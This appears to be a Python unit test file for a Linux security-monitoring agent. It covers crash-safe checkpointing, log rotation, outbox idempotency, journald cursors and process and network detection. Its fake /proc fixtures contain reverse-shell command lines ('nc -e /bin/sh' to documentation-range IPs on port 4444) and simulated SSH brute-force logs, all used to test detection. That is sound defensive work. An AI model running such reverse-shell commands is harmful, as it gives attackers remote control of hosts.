import dataclasses
import hashlib
import json
import logging
import os
import shutil
import subprocess
import tempfile
import unittest
from unittest.mock import MagicMock, patch

from canonical import canonicalize_tgam_rcc_v1
from collectors.auth_log_collector import AuthLogCollector
from collectors.network_collector import NetworkCollector, NetworkMonitorCollector
from collectors.process_collector import ProcessCollector, ProcessMonitorCollector
from config.settings import config
from core.agent_identity import AgentIdentity
from core.checkpoint import CheckpointManager
from detection.detector import DetectionEngine
from normalizer.ubuntu_event_normalizer import UbuntuEventNormalizer
from output.builder import DetectionEventBuilder
from pipeline import UbuntuDetectionPipeline
from transport.delivery import DeliveryManager
from transport.outbox import Outbox, TransitionOutbox


class TestUbuntuPhaseD(unittest.TestCase):
    def setUp(self):
        self.test_dir = tempfile.mkdtemp()
        self.log_path = os.path.join(self.test_dir, "auth.log")
        self.state_dir = os.path.join(self.test_dir, "state")
        self.det_dir = os.path.join(self.test_dir, "detections")
        self.outbox_db = os.path.join(self.test_dir, "outbox.db")
        self.proc_dir = os.path.join(self.test_dir, "proc")
        os.makedirs(self.state_dir, exist_ok=True)
        os.makedirs(self.det_dir, exist_ok=True)
        os.makedirs(self.proc_dir, exist_ok=True)

        self._orig_cfg = {
            "execution_mode": config.execution_mode,
            "data_dir": config.data_dir,
            "auth_log_path": config.auth_log_path,
            "checkpoint_dir": config.checkpoint_dir,
            "detection_output_dir": config.detection_output_dir,
            "outbox_db_path": config.outbox_db_path,
            "proc_dir": config.proc_dir,
            "net_tcp_paths": config.net_tcp_paths,
            "enable_process_collection": config.enable_process_collection,
            "enable_network_collection": config.enable_network_collection,
            "soc_agent_api_token": getattr(config, "soc_agent_api_token", None),
        }

        config.execution_mode = "TEST"
        config.data_dir = self.test_dir
        config.auth_log_path = self.log_path
        config.checkpoint_dir = self.state_dir
        config.detection_output_dir = self.det_dir
        config.outbox_db_path = self.outbox_db
        config.proc_dir = self.proc_dir
        config.net_tcp_paths = None
        config.enable_process_collection = True
        config.enable_network_collection = True
        self.logger = logging.getLogger("TestUbuntuPhaseD")

    def tearDown(self):
        for k, v in self._orig_cfg.items():
            setattr(config, k, v)
        shutil.rmtree(self.test_dir, ignore_errors=True)

    # ------------------------------------------------------------------
    # 1. Identity uniqueness across epochs & crash-injection boundaries
    # ------------------------------------------------------------------
    def test_identical_record_id_across_epochs_produces_distinct_ids(self):
        identity = AgentIdentity(self.test_dir)
        normalizer = UbuntuEventNormalizer(identity, self.logger)
        raw_epoch1 = {
            "record_id": 1,
            "byte_offset": 100,
            "timestamp": "2026-11-29T10:00:00+00:00",
            "hostname": "ubuntu-emp",
            "process": "sshd",
            "pid": 2001,
            "auth_status": "failed",
            "username": "alice",
            "source_ip": "10.0.0.50",
            "event_subtype": "ssh_login_failure",
            "raw_message": "Failed password for alice from 10.0.0.50 port 51000 ssh2",
            "channel": "auth.log",
            "epoch": 1,
        }
        raw_epoch2 = dict(raw_epoch1, epoch=2)

        norm1 = normalizer.normalize(raw_epoch1, source_name="auth.log", epoch=1)
        norm2 = normalizer.normalize(raw_epoch2, source_name="auth.log", epoch=2)
        self.assertNotEqual(norm1["event_id"], norm2["event_id"])

        # Feed 5 attempts in epoch 1, then 5 attempts in epoch 2 with identical record_ids 1..5
        engine1 = DetectionEngine(self.logger)
        det1 = None
        for rid in range(1, 6):
            r = dict(raw_epoch1, record_id=rid, timestamp=f"2026-11-29T10:00:0{rid}+00:00")
            n = normalizer.normalize(r, source_name="auth.log", epoch=1)
            for res in engine1.process_event(n):
                det1 = DetectionEventBuilder.build(n, res)

        engine2 = DetectionEngine(self.logger)
        det2 = None
        for rid in range(1, 6):
            r = dict(raw_epoch2, record_id=rid, timestamp=f"2026-11-29T10:01:0{rid}+00:00")
            n = normalizer.normalize(r, source_name="auth.log", epoch=2)
            for res in engine2.process_event(n):
                det2 = DetectionEventBuilder.build(n, res)

        self.assertIsNotNone(det1)
        self.assertIsNotNone(det2)
        self.assertEqual(det1.evidence["schema_version"], "2.0")
        self.assertNotEqual(det1.source_event_id, det2.source_event_id)
        self.assertNotEqual(det1.detection_event_id, det2.detection_event_id)

        # Enqueue both into Outbox -> zero collision / zero conflict
        outbox = Outbox(self.outbox_db, self.logger)
        d1 = dataclasses.asdict(det1)
        d2 = dataclasses.asdict(det2)
        self.assertTrue(outbox.add_event(d1, fail_on_full=True))
        self.assertTrue(outbox.add_event(d2, fail_on_full=True))
        self.assertIsNone(outbox.get_conflict(d1["detection_event_id"]))
        self.assertIsNone(outbox.get_conflict(d2["detection_event_id"]))
        self.assertEqual(len(outbox.get_pending_events()), 2)

        # Verify v2 detection ID matches manifest formula and v1 legacy fallback works when epoch is None
        expected_v2 = hashlib.sha256(
            f"{identity.agent_id}|{det1.source_event_id}|{det1.detection_type}|{det1.detector_revision}".encode("utf-8")
        ).hexdigest()
        self.assertEqual(det1.detection_event_id, expected_v2)

        # Legacy v1 path: 5 distinct records (record_id 1..5) without epoch -> legacy pipe detection ID
        norm_legacy = normalizer.normalize(
            dict(raw_epoch1, epoch=None, record_id=5, timestamp="2026-11-29T10:00:05+00:00"),
            source_name="auth.log",
            epoch=None,
        )
        engine_legacy = DetectionEngine(self.logger)
        for rid in range(1, 5):
            r = dict(raw_epoch1, epoch=None, record_id=rid, timestamp=f"2026-11-29T10:00:0{rid}+00:00")
            engine_legacy.process_event(normalizer.normalize(r, source_name="auth.log", epoch=None))
        res_legacy = engine_legacy.process_event(norm_legacy)
        det_legacy = DetectionEventBuilder.build(norm_legacy, res_legacy[0])
        expected_v1 = hashlib.sha256(
            f"{identity.agent_id}|{det_legacy.source_event_id}|{det_legacy.detection_type}|{det_legacy.detector_name}".encode("utf-8")
        ).hexdigest()
        self.assertEqual(det_legacy.detection_event_id, expected_v1)

    def test_restart_without_rotation_preserves_epoch_and_duplicate_transition_idempotent(self):
        with open(self.log_path, "w", encoding="utf-8") as f:
            f.write("Oct 11 21:00:00 ubuntu-srv sshd[101]: Accepted publickey for alice from 10.0.0.1 port 2222 ssh2\n")

        c1 = AuthLogCollector(self.log_path, self.logger, agent_id="agent-u1", channel="auth.log")
        c1.initialize()
        evs = c1.collect_once()
        c1.update_checkpoint(evs[-1]["record_id"], evs[-1]["byte_offset"])

        # Restart without rotating file
        c2 = AuthLogCollector(self.log_path, self.logger, agent_id="agent-u1", channel="auth.log")
        c2.initialize()
        self.assertEqual(c2.current_epoch, 1)
        self.assertEqual(c2.collect_once(), [])
        self.assertEqual(c2.current_epoch, 1)

        # Duplicate transition add into TransitionOutbox is idempotent by transition_id
        tx = CheckpointManager.build_rotation_transition(
            agent_id="agent-u1",
            channel="auth.log",
            previous_epoch=1,
            target_epoch=2,
            previous_inode=100,
            new_inode=200,
            previous_offset=500,
            new_size=50,
        )
        t_outbox = TransitionOutbox(self.outbox_db, self.logger)
        t_outbox.add_transition(tx)
        t_outbox.add_transition(tx)
        self.assertEqual(len(t_outbox.get_pending_transitions()), 1)

    def _write_ssh_bruteforce_log(self, count: int = 5):
        with open(self.log_path, "w", encoding="utf-8") as f:
            for i in range(count):
                f.write(
                    f"Oct 11 21:00:0{i} ubuntu-srv sshd[{1100+i}]: Failed password for mallory from 203.0.113.10 port 4400{i} ssh2\n"
                )

    def test_crash_before_outbox_insert_leaves_checkpoint_unadvanced_and_replays_cleanly(self):
        # 1. Multi-record batch stops before the failing 5th auth record (prefix 4 saved, failing 5th not skipped)
        self._write_ssh_bruteforce_log(5)
        self._create_fake_proc_entry(
            4141,
            "bash",
            ["bash", "-c", "nc -e /bin/sh 198.51.100.25 4444"],
        )
        pipeline = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
        pipeline.initialize()

        with patch.object(pipeline.outbox, "add_event", side_effect=RuntimeError("simulated crash before outbox")):
            pipeline.process_batch()

        ckpt_auth = pipeline.collector.checkpoint_manager.load_checkpoint()
        self.assertEqual(ckpt_auth["last_record_id"], 4)
        ckpt_proc = pipeline.process_collector.checkpoint_manager.load_checkpoint()
        self.assertEqual(ckpt_proc["last_record_id"], 0)
        self.assertEqual(len(pipeline.outbox.get_pending_events()), 0)
        pipeline.shutdown()

        # 2. Re-start & process: process detection replays record 1 cleanly (seen_keys wasn't persisted on crash) -> checkpoint advances
        pipeline2 = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
        pipeline2.initialize()
        pipeline2.process_batch()
        ckpt2_auth = pipeline2.collector.checkpoint_manager.load_checkpoint()
        self.assertEqual(ckpt2_auth["last_record_id"], 5)
        ckpt2_proc = pipeline2.process_collector.checkpoint_manager.load_checkpoint()
        self.assertEqual(ckpt2_proc["last_record_id"], 1)
        self.assertEqual(len(pipeline2.outbox.get_pending_events()), 1)
        pipeline2.shutdown()

    def test_crash_after_outbox_insert_before_checkpoint_save_is_idempotent(self):
        self._write_ssh_bruteforce_log(5)
        with patch("transport.client.TransportClient.send_event", return_value=(False, False, "Connection refused")):
            pipeline = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
            pipeline.initialize()

            with patch.object(pipeline.collector, "update_checkpoint", side_effect=RuntimeError("crash before checkpoint save")):
                with self.assertRaises(RuntimeError):
                    pipeline.process_batch()

            # Event already landed in outbox, checkpoint still 0
            pending_before = pipeline.outbox.get_pending_events()
            self.assertEqual(len(pending_before), 1)
            det_id = pending_before[0]["detection_event_id"]
            self.assertEqual(pipeline.collector.checkpoint_manager.load_checkpoint()["last_record_id"], 0)
            pipeline.shutdown()

            # Restart replays raw log from 0 -> identical v2 ID & payload_hash -> idempotent outbox -> checkpoint advances
            pipeline2 = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
            pipeline2.initialize()
            pipeline2.process_batch()
            self.assertEqual(len(pipeline2.outbox.get_pending_events()), 1)
            self.assertIsNone(pipeline2.outbox.get_conflict(det_id))
            self.assertEqual(pipeline2.collector.checkpoint_manager.load_checkpoint()["last_record_id"], 5)
            pipeline2.shutdown()

    def test_crash_during_rotation_before_transition_drain_and_before_http_ack(self):
        # 1. Seed initial read
        with open(self.log_path, "w", encoding="utf-8") as f:
            f.write("Oct 11 21:00:00 ubuntu-srv sshd[900]: Accepted publickey for alice from 10.0.0.2 port 1000 ssh2\n" * 3)
        c1 = AuthLogCollector(self.log_path, self.logger, agent_id="agent-rot", channel="auth.log")
        c1.initialize()
        evs = c1.collect_once()
        c1.update_checkpoint(evs[-1]["record_id"], evs[-1]["byte_offset"])

        # 2. Truncate / rotate file
        with open(self.log_path, "w", encoding="utf-8") as f:
            f.write("Oct 11 21:05:00 ubuntu-srv sshd[901]: Accepted publickey for bob from 10.0.0.3 port 1001 ssh2\n")

        c2 = AuthLogCollector(self.log_path, self.logger, agent_id="agent-rot", channel="auth.log")
        c2.initialize()
        evs2 = c2.collect_once()
        self.assertEqual(c2.current_epoch, 2)
        self.assertEqual(len(c2.pending_transitions), 1)
        self.assertEqual(len(evs2), 1)

        # Simulated crash AFTER collect_once() saved pending_transition in checkpoint, BEFORE draining to TransitionOutbox
        c3 = AuthLogCollector(self.log_path, self.logger, agent_id="agent-rot", channel="auth.log")
        c3.initialize()
        drained = c3.drain_pending_transitions()
        self.assertEqual(len(drained), 1)
        self.assertEqual(drained[0]["target_epoch"], 2)

        t_outbox = TransitionOutbox(self.outbox_db, self.logger)
        t_outbox.add_transition(drained[0])

        # Simulated crash BEFORE HTTP ack: TransitionTransportClient fails first attempt, succeeds on retry
        mock_t_client = MagicMock()
        mock_t_client.send_transition.side_effect = [
            (False, False, "simulated timeout before ack"),
            (True, False, None),
        ]
        outbox = Outbox(self.outbox_db, self.logger)
        mock_ev_client = MagicMock()
        dm = DeliveryManager(outbox, mock_ev_client, self.logger, transition_outbox=t_outbox, transition_client=mock_t_client)

        dm.process_outbox(now=1000.0)
        self.assertEqual(len(t_outbox.get_pending_transitions()), 1)

        # Retry after persisted transient backoff elapses
        dm.process_outbox(now=1010.0)
        self.assertEqual(len(t_outbox.get_pending_transitions()), 0)

    def test_crash_after_soc_ingest_before_mark_delivered_replays_idempotently(self):
        outbox = Outbox(self.outbox_db, self.logger)
        ev = {
            "detection_event_id": "det-" + "a" * 60,
            "source_event_id": "src-" + "b" * 60,
            "timestamp": "2026-11-29T10:00:00+00:00",
            "agent_id": "agent-u",
            "hostname": "ubuntu-emp",
            "os": "Linux",
            "event_type": "linux_auth",
            "source_ip": "10.0.0.1",
            "username": "mallory",
            "severity": "HIGH",
            "detection_type": "brute_force",
            "confidence": 0.9,
            "channel": "auth.log",
            "channel_epoch": 1,
            "evidence": {"schema_version": "2.0"},
        }
        ev["payload_hash"] = hashlib.sha256(canonicalize_tgam_rcc_v1(ev)).hexdigest()
        outbox.add_event(ev, fail_on_full=True)

        client = MagicMock()
        client.send_event.side_effect = [
            (True, False, None),  # 1st send ingested on server
            (True, True, None),   # 2nd send after crash returns server duplicate=True idempotently
        ]
        dm = DeliveryManager(outbox, client, self.logger)

        orig_mark = outbox.mark_delivered
        calls = {"n": 0}

        def crash_then_mark(event_id):
            calls["n"] += 1
            if calls["n"] == 1:
                raise RuntimeError("crash before mark_delivered")
            return orig_mark(event_id)

        with patch.object(outbox, "mark_delivered", side_effect=crash_then_mark):
            with self.assertRaises(RuntimeError):
                dm.process_outbox()
            self.assertEqual(len(outbox.get_pending_events()), 1)

            dm.process_outbox()
            self.assertEqual(calls["n"], 2)
            self.assertEqual(len(outbox.get_pending_events()), 0)

    # ------------------------------------------------------------------
    # 2. Process telemetry wiring, deduplication, redaction
    # ------------------------------------------------------------------
    def _create_fake_proc_entry(self, pid: int, comm: str, cmdline_args, ppid: int = 1, uid: int = 1000):
        p_dir = os.path.join(self.proc_dir, str(pid))
        os.makedirs(p_dir, exist_ok=True)
        with open(os.path.join(p_dir, "comm"), "w", encoding="utf-8") as f:
            f.write(comm + "\n")
        with open(os.path.join(p_dir, "cmdline"), "wb") as f:
            f.write(b"\x00".join(arg.encode("utf-8") for arg in cmdline_args) + b"\x00")
        with open(os.path.join(p_dir, "status"), "w", encoding="utf-8") as f:
            f.write(f"Name:\t{comm}\nPPid:\t{ppid}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\n")

    def test_process_pipeline_wiring_dedup_and_redaction(self):
        self._create_fake_proc_entry(
            4242,
            "bash",
            ["bash", "-c", "nc -e /bin/sh 198.51.100.25 4444 --password=SuperSecretValue"],
            ppid=100,
            uid=1000,
        )

        pipeline = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
        pipeline.initialize()
        pipeline.process_batch()

        jsonl_path = os.path.join(self.det_dir, "detections.jsonl")
        self.assertTrue(os.path.exists(jsonl_path))
        with open(jsonl_path, "r", encoding="utf-8") as f:
            lines = [json.loads(line) for line in f if line.strip()]
        self.assertEqual(len(lines), 1)
        det = lines[0]
        self.assertEqual(det["detection_type"], "suspicious_process_execution")
        self.assertEqual(det["channel"], "proc")
        self.assertEqual(det["channel_epoch"], 1)
        self.assertEqual(det["evidence"]["pid"], 4242)
        self.assertNotIn("SuperSecretValue", det["evidence"]["cmdline"])
        self.assertIn("[REDACTED]", det["evidence"]["cmdline"])
        self.assertEqual(len(pipeline.outbox.get_pending_events()), 1)

        # Second snapshot with identical process produces ZERO new detections or outbox entries
        pipeline.process_batch()
        self.assertEqual(len(pipeline.outbox.get_pending_events()), 1)
        with open(jsonl_path, "r", encoding="utf-8") as f:
            self.assertEqual(len([l for l in f if l.strip()]), 1)
        pipeline.shutdown()

    # ------------------------------------------------------------------
    # 3. Network telemetry wiring, permission visibility & deduplication
    # ------------------------------------------------------------------
    def test_network_collector_permission_denied_fallback_and_resolved_fd_mapping(self):
        tcp_file = os.path.join(self.test_dir, "proc_net_tcp")
        # Local 127.0.0.1:41000 -> Remote 198.51.100.44:4444 (0x2C6433C6 in little-endian: C6.33.64.2C -> 198.51.100.44, port 0x115C = 4444)
        # 198 = C6, 51 = 33, 100 = 64, 44 = 2C => 2C6433C6
        with open(tcp_file, "w", encoding="utf-8") as f:
            f.write("  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n")
            f.write("   0: 0100007F:A028 2C6433C6:115C 01 00000000:00000000 00:00000000 00000000  1000        0 98765 1 00000000 0 0 0 10 -1\n")

        self._create_fake_proc_entry(555, "nc", ["nc", "198.51.100.44", "4444"])
        os.makedirs(os.path.join(self.proc_dir, "555", "fd"), exist_ok=True)
        with open(os.path.join(self.proc_dir, "555", "fd", "3"), "w", encoding="utf-8") as f:
            f.write("placeholder")

        nc = NetworkCollector(self.logger)

        # Case A: /proc/555/fd raises PermissionError -> explicit unavailable_permission_denied
        orig_listdir = os.listdir

        def listdir_fd_denied(path):
            if os.path.basename(os.path.normpath(path)) == "fd":
                raise PermissionError("Operation not permitted")
            return orig_listdir(path)

        with patch("collectors.network_collector.os.listdir", side_effect=listdir_fd_denied):
            denied_sockets = nc.collect_sockets(tcp_paths=[tcp_file], proc_dir=self.proc_dir)
        self.assertEqual(len(denied_sockets), 1)
        self.assertEqual(denied_sockets[0]["remote_ip"], "198.51.100.44")
        self.assertEqual(denied_sockets[0]["remote_port"], 4444)
        self.assertEqual(denied_sockets[0]["process_visibility"], "unavailable_permission_denied")
        self.assertIsNone(denied_sockets[0]["pid"])
        self.assertEqual(denied_sockets[0]["visibility"], "socket_snapshot")

        # Case B: /proc/555/fd resolves socket:[98765] -> pid 555, comm nc
        def fake_readlink(path):
            if path.endswith(os.path.join("555", "fd", "3")):
                return "socket:[98765]"
            raise OSError("not a symlink")

        with patch("collectors.network_collector.os.readlink", side_effect=fake_readlink):
            config.net_tcp_paths = [tcp_file]
            config.enable_process_collection = False
            config.enable_network_collection = True
            pipeline = UbuntuDetectionPipeline(self.logger, execution_mode="TEST")
            pipeline.initialize()
            pipeline.process_batch()

            pending = pipeline.outbox.get_pending_events()
            self.assertEqual(len(pending), 1)
            ev = json.loads(pending[0]["event_data"])
            self.assertEqual(ev["detection_type"], "suspicious_network_connection")
            self.assertEqual(ev["channel"], "net_proc")
            self.assertEqual(ev["evidence"]["pid"], 555)
            self.assertEqual(ev["evidence"]["process_name"], "nc")
            self.assertEqual(ev["evidence"]["process_visibility"], "resolved")
            self.assertEqual(ev["evidence"]["visibility"], "socket_snapshot")

            # Second poll with unchanged socket produces zero duplicate detections
            pipeline.process_batch()
            self.assertEqual(len(pipeline.outbox.get_pending_events()), 1)
            pipeline.shutdown()

    # ------------------------------------------------------------------
    # 4. Journald durable cursor & fail-closed behavior
    # ------------------------------------------------------------------
    def test_journald_durable_cursor_resume_and_fail_closed_on_invalid_cursor(self):
        missing_log = os.path.join(self.test_dir, "does_not_exist_auth.log")
        collector = AuthLogCollector(
            missing_log,
            self.logger,
            enable_journald_fallback=True,
            agent_id="agent-j",
            channel="auth.log",
        )
        collector.initialize()

        first_out = (
            "2026-11-29T10:00:01+0000 host1 sshd[10]: Failed password for root from 198.51.100.77 port 50000 ssh2\n"
            "-- cursor: s=cur1;i=1;b=abc\n"
        )
        second_out = (
            "2026-11-29T10:00:05+0000 host1 sshd[11]: Failed password for root from 198.51.100.77 port 50001 ssh2\n"
            "-- cursor: s=cur2;i=2;b=abc\n"
        )

        with patch("shutil.which", return_value="/usr/bin/journalctl"), patch("subprocess.run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0, stdout=first_out, stderr="")
            evs1 = collector.collect_once()
            self.assertEqual(len(evs1), 1)
            self.assertFalse(any(arg.startswith("--after-cursor") for arg in mock_run.call_args[0][0]))
            collector.update_checkpoint(evs1[0]["record_id"], 0)

        # Restart and verify --after-cursor=s=cur1;i=1;b=abc is passed
        collector2 = AuthLogCollector(
            missing_log,
            self.logger,
            enable_journald_fallback=True,
            agent_id="agent-j",
            channel="auth.log",
        )
        collector2.initialize()
        self.assertEqual(collector2.journal_cursor, "s=cur1;i=1;b=abc")

        with patch("shutil.which", return_value="/usr/bin/journalctl"), patch("subprocess.run") as mock_run:
            mock_run.return_value = MagicMock(returncode=0, stdout=second_out, stderr="")
            evs2 = collector2.collect_once()
            self.assertEqual(len(evs2), 1)
            cmd = mock_run.call_args[0][0]
            self.assertIn("--after-cursor=s=cur1;i=1;b=abc", cmd)
            collector2.update_checkpoint(evs2[0]["record_id"], 0)
            self.assertEqual(collector2.journal_cursor, "s=cur2;i=2;b=abc")

        # Invalid/pruned cursor fails closed WITHOUT calling -n N fallback replay
        with patch("shutil.which", return_value="/usr/bin/journalctl"), patch(
            "subprocess.run",
            side_effect=subprocess.CalledProcessError(returncode=1, cmd=["journalctl"], stderr="Failed to seek to cursor"),
        ) as mock_run:
            evs3 = collector2.collect_once()
            self.assertEqual(evs3, [])
            self.assertEqual(mock_run.call_count, 1)
            self.assertEqual(collector2.continuity_status, "DISCONTINUITY_CURSOR_UNAVAILABLE")
            health = collector2.get_health_status()
            self.assertEqual(health["continuity_status"], "DISCONTINUITY_CURSOR_UNAVAILABLE")
            self.assertEqual(health["status"], "DEGRADED")


if __name__ == "__main__":
    unittest.main()
